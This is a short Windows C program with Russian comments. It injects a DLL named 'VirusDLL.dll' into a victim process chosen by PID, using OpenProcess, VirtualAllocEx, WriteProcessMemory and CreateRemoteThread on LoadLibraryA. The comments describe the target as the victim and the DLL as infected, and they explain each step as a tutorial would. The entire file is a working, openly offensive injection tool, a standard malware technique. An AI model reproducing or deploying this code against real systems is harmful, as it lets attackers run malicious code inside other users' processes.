
#include <Windows.h>
#include <winerror.h>

#include <stdio.h>

// программа инжектор зараженной dll, запускается напрямую из командно строки. Принимает на вход 1 параметр - PID процесса, в который будем внедрять dll
// алгоритм из 4 шагов
// 1 - открыть процесс жертву с нужными правами
// 2- выделить в его адресном пространстве память под название внедряемой dll
// 3 - записать туда имя dll как обычную строку
// 4 - узнать адрес функции LoadLibraryA в Kernel32.dll ( эта либа у всех процессов по одному адресу) чтобы потом начать выполнение прямо с LoadLibraryA
 // по сути заставляем жертву процесс самому вызвать LoadLibraryA(VirusDLL.dll)
int main(int argc, char* argv[])
{
    char szDLLPathToInject[] = { "VirusDLL.dll" }; // dll, которую будем подгружать в жертву
    int nDLLPathLen = lstrlenA(szDLLPathToInject);
    int nTotBytesToAllocate = nDLLPathLen + 1; // длина имени dll + 1 ( +1 байт на 0 в конце '\0')

    // открываем процесс жертву, PID берем из параметра входа 
    HANDLE hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, atoi(argv[1]));

    // выделяем память в адресном пространстве процесса жертвы ( сколько памяти выделть посчитали заарнее )
    LPVOID lpHeapBaseAddress1 = VirtualAllocEx(hProcess, NULL, nTotBytesToAllocate, MEM_COMMIT, PAGE_READWRITE);

    // записываем в этот выделенный участок памяти в адресном пространстве процесса имя зараженной dll
    SIZE_T lNumberOfBytesWritten = 0;
    WriteProcessMemory(hProcess, lpHeapBaseAddress1, szDLLPathToInject, nTotBytesToAllocate, &lNumberOfBytesWritten);

    // находим адрес функции LoadLibraryA в Kernel32.dll ( она загружается по ожному базовому адреу во всех процессах, это главный трюк)
    LPTHREAD_START_ROUTINE lpLoadLibraryStartAddress = (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleW(L"Kernel32.dll"), "LoadLibraryA");

    // создаем удаленный поток которыц стартует с LoadLibraryA ( он будет вызывать LoadLibraryA(lpHeapBaseAddress1) )
    CreateRemoteThread(hProcess, NULL, 0, lpLoadLibraryStartAddress, lpHeapBaseAddress1, 0, NULL);

    // закрываем хэндл процесса
    CloseHandle(hProcess);
    return 0;
}